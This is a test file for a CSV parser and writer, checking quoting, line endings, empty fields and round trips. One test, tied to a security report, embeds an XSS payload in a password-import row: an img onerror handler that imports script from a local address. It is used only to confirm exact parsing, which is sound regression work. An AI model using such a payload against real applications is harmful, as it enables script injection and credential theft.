import { describe, expect, test } from "bun:test";

import { CsvError, parseCsv, toCsv } from "../src/core/csv.ts";

describe("parseCsv", () => {
  test("reads plain rows", () => {
    expect(parseCsv("a,b,c\n1,2,3\n")).toEqual([
      ["a", "b", "c"],
      ["1", "2", "3"],
    ]);
  });

  test("reads quoted fields with commas, quotes and line breaks", () => {
    expect(parseCsv('name,note\n"a, b","say ""hi""\nsecond line"\n')).toEqual([
      ["name", "note"],
      ["a, b", 'say "hi"\nsecond line'],
    ]);
  });

  test("accepts windows line endings, a byte order mark and a missing final line break", () => {
    expect(parseCsv("﻿a,b\r\n1,2")).toEqual([
      ["a", "b"],
      ["1", "2"],
    ]);
  });

  test("keeps empty fields and skips empty lines", () => {
    expect(parseCsv("a,,c\n\n,,\n")).toEqual([
      ["a", "", "c"],
      ["", "", ""],
    ]);
  });

  test("keeps quotes inside unquoted fields", () => {
    expect(parseCsv('a"b,c\n')).toEqual([['a"b', "c"]]);
  });

  test("refuses an unterminated quote", () => {
    expect(() => parseCsv('a,"b\n')).toThrow(CsvError);
  });

  test("reads the row from the security report", () => {
    const rows = parseCsv(
      'url,username,password,extra,name,grouping,fav\nSecretWebsite-56841,"<img src=x\nonerror=""import(\'http://127.0.0.1:19000/x\')"">",ImportedSecret-56841!,extra,note-56841,Example,0\n',
    );

    expect(rows[1]![1]).toBe(
      "<img src=x\nonerror=\"import('http://127.0.0.1:19000/x')\">",
    );
  });
});

describe("toCsv", () => {
  test.each([
    [["plain", "with,comma", 'with "quote"', "line\nbreak", " padded ", ""]],
    [["=SUM(A1)", "č ž 🔑", "\r\n"]],
  ])("round trips %p", (row) => {
    expect(
      parseCsv(
        toCsv([
          ["header", "row", "values", "a", "b", "c"].slice(0, row.length),
          row,
        ]),
      ),
    ).toEqual([
      ["header", "row", "values", "a", "b", "c"].slice(0, row.length),
      row,
    ]);
  });
});
